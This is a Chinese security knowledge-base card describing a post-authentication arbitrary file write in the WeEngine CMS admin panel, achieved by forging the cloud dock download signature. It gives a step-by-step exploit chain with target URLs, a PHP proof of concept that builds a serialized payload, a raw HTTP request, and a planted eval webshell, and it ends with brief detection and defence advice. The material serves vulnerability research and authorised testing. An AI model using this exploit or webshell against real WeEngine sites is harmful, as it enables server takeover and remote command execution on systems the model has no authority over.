---
id: web-php-weengine-cloud-dock-download-signature-file-write
title: 微擎后台 cloud dock download 签名伪造：借 authkey 与 cloud_transtoken 还原 md5 签名写入任意 PHP 文件
type: scenario
domain: web
path: web/php
technique: weengine-dock-download-md5-signature-arbitrary-file-write
tags:
- php
- weengine
- cms
- arbitrary-file-write
- signature-forgery
- authcode
- webshell
- backup
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1198
  verified_at: '2026-12-14T00:00:52+08:00'
  notes: 已对照原文全文与全部图片核对：dock.ctrl.php download 的 authcode token 还原、md5 签名拼接、路径分支与写入落盘、database.ctrl.php 自定义后缀备份、core_cache 中 cloud_transtoken 读取及写文件成功截图均一致；已修正路径前缀判断为以 /web/ 或 /framework/ 开头；未验证点：PoC 为按源码复算
url: /docs/web/php/web-php-weengine-cloud-dock-download-signature-file-write/
draft: false
kb_aliases:
- 微擎 dock download 任意文件写入
- WeEngine 后台 getshell
- cloud_transtoken 签名伪造
- authcode 解密 token
- 自定义数据库备份路径
- dock.ctrl.php 文件写入
---

## 一句话结论

微擎后台 `c=cloud&a=dock&do=download` 接口在写入文件前只校验 `sign = md5(md5(内容) . path . token)`，其中 `token` 是 `authcode(cache_load('cloud_transtoken'), 'DECODE')`；拥有后台管理员权限并掌握 `data/config.php` 的 `authkey` 时，可先触发 `cloud_transtoken` 写入 `core_cache`，再通过自定义后缀的数据库备份读出该值、用 `authcode` 解出 token，自行算出合法签名，把任意内容写到站点根目录下任意路径（不含 `/web/`、`/framework/` 前缀时落到 `IA_ROOT`），写入 PHP 即 getshell。

## 原理

- 写入点：`web/source/cloud/dock.ctrl.php` 的 `do=download` 分支。POST body 先尝试 `base64_decode`，若还原不一致则直接用原文；`iunserializer($data)` 得到 `$ret`，`$file = base64_decode($ret['file'])`，存在 `gzcompress/gzuncompress` 时再 `gzuncompress($file)`。
- 签名：`$token = authcode(cache_load(cache_system_key('cloud_transtoken')), 'DECODE'); $string = md5($file) . $ret['path'] . $token; if (!empty($token) && md5($string) === $ret['sign']) { ... }`。签名算法全部可复算，唯一的秘密是 `token`。
- token 来源：`framework/model/cloud.mod.php` 的 `cloud_build_transtoken()` 调用云 API 后把 `authcode($ret['token'], 'ENCODE')` 通过 `cache_write()` 写入 `core_cache` 表（`pdo_insert('core_cache', ...)`）。`authcode` 的密钥是 `md5($GLOBALS['_W']['config']['setting']['authkey'])`（`framework/function/global.func.php`），因此拿到 `authkey` 即可对 `core_cache` 中的值解码。
- 触发链：访问 `web/index.php?c=cloud&a=profile`（站点已注册云服务、`site.key`/`site.token` 非空）→ `cloud_site_info()` → `cloud_api('site/info')`；`cloud_api` 中只要 `method != 'site/token/index'` 就调用 `cloud_build_transtoken()`，从而把 `cloud_transtoken` 写入数据库。
- 落盘路径：`$path = $patch_path . $ret['path']`，其中 path 以 `/web/` 或 `/framework/` 开头时 `$patch_path = IA_ROOT . '/data/patch/upgrade/' . date('Ymd')`，否则 `$patch_path = IA_ROOT`；随后 `@mkdirs(dirname($path))` + `file_put_contents($path, $file)`，并二次校验 `md5(md5_file($path) . path . token) === sign` 后 `exit('success')`。因此 path 取 `/pppaaa.php` 这类不以 `/web/` 或 `/framework/` 开头的值即写到站点根目录。
- 数据库备份路径可控：`web/source/system/database.ctrl.php` 中 `folder_suffix`、`volume_suffix` 可由请求参数指定（过滤 `/[^0-9A-Za-z-_]/`），否则默认随机；备份落在 `IA_ROOT/data/backup/<folder_suffix>/volume-<volume_suffix>-N.sql`，使攻击者能在触发 token 写入后按已知 URL 直接下载最新备份、读取 `core_cache` 中的 `cloud_transtoken`。
- 危害：管理员权限 + 云服务已注册 + `authkey` 三者具备即可绕过签名校验写任意文件，最终在 Web 根目录落 PHP 后门执行命令。

## 触发条件

- 已取得微擎后台管理员权限（口令还原、弱口令、越权等）。
- 站点已注册微擎云服务（`site.key`、`site.token` 非空），`profile` 访问能触发 `cloud_build_transtoken`。
- 已获得 `data/config.php` 的 `authkey`（源码/备份泄漏，或后台"木马查杀-查看文件"读取）。
- 能通过数据库备份（或其他方式）读到 `core_cache` 中最新写入的 `cloud_transtoken`；备份需在 token 写入之后生成。

## 利用步骤

1. 登录后台并更新缓存，确认站点已注册云服务。
2. 访问 `http://target/web/index.php?c=cloud&a=profile`，触发 `cloud_api('site/info')` → `cloud_build_transtoken()`，把 `cloud_transtoken` 写入 `core_cache`。
3. 关闭站点（数据库备份要求站点关闭状态），用自定义后缀生成备份：
   `http://target/web/index.php?c=system&a=database&do=backup&status=1&start=2&folder_suffix=123&volume_suffix=456`
   备份地址变为可预测的 `http://target/data/backup/123/volume-456-1.sql`（多分卷依次 `volume-456-2.sql`…）。
4. 下载备份，检索 `cloud_transtoken` 得到其 `authcode` 编码值（形如 `(we7:cloud_transtoken','s:82:"..."')`）。
5. 用 `data/config.php` 的 `authkey` 对该值做 `authcode(..., 'DECODE')` 得到明文 token。
6. 构造 `$file = base64_encode(gzcompress('<?php ... ?>'))`，`sign = md5(md5($content) . $path . $token)`，序列化为 `a:3:{file,path,sign}`。
7. POST 到 `http://target/web/index.php?c=cloud&a=dock&do=download`，body 为上述序列化串（原文直传即可，无需 base64 外层）。
8. 访问 `http://target/pppaaa.php` 执行命令。

## PoC

payload 生成（在本地引入微擎 `global.func.php` 或复制其 `authcode()` 实现）：

```php
<?php
// $authkey 来自目标 data/config.php；$stored 为数据库备份中 cloud_transtoken 的值
$token = authcode($stored, 'DECODE', $authkey);

$content = '<?php eval($_POST["cmd"]);?>';
$path    = '/pppaaa.php';                 // 不以 /web/ 或 /framework/ 开头 → IA_ROOT
$file    = base64_encode(gzcompress($content));
$sign    = md5(md5($content) . $path . $token);

echo serialize(array('file' => $file, 'path' => $path, 'sign' => $sign));
```

请求：

```http
POST /web/index.php?c=cloud&a=dock&do=download HTTP/1.1
Host: target
Cookie: <后台会话>
Content-Type: application/x-www-form-urlencoded

a:3:{s:4:"file";s:<len>:"<base64(gzcompress(内容))>";s:4:"path";s:<len>:"/pppaaa.php";s:4:"sign";s:32:"<sign>";}
```

成功返回 `success`，随后访问 `/pppaaa.php` 即为 PHP 代码执行。说明：序列化 payload 结构取自原文截图，签名构造与代码分支按源码复算；未在真实目标执行，仅限授权测试。

## 变体与关联

- 变体：path 以 `/web/` 或 `/framework/` 开头时文件落入 `data/patch/upgrade/<Ymd>/` 下，同样可访问，可用于覆盖升级补丁目录内文件。
- 变体：无整站备份时，`authkey` 可由后台"木马查杀-查看文件"读取 `data/config.php` 获得；`cloud_transtoken` 也可借助任意数据库读取/导出能力获取。
- 变体：自定义 `folder_suffix`/`volume_suffix` 只允许 `[0-9A-Za-z-_]`；不自定义时目录为 `时间戳_8位随机`、分卷为 `volume-10位随机-N.sql`，需从备份列表页面获取实际名称。
- 关联：同文的"备份泄露破解管理员口令"卡提供后台入口；"木马查杀查看文件"卡提供 `authkey` 读取；通用模式可对照其它 CMS"后台签名/令牌校验可复算导致任意文件写入"的案例。
- 边界：站点未注册云服务时 `site.token` 为空、token 校验不通过；备份生成晚于 token 写入才含有效值；`authkey` 未知则无法解码 token；`open_basedir`/目录权限限制写目录时失败。

## 检测与防御

- 检测：后台出现 `c=cloud&a=dock&do=download` 请求（正常业务罕见）；短时间内访问 `c=cloud&a=profile` 后立即生成数据库备份并下载；`data/backup` 目录出现自定义后缀文件；站点根目录新增 PHP 文件。
- 防御：`dock download` 的签名改用服务端持有且不落库可逆存储的密钥（避免 `authkey` 可逆还原 token）；限制后台备份目录不可 Web 访问、备份文件加密；后台仅允许可信 IP；定期检查 Web 根目录新增可执行文件与 `core_cache` 异常写入。
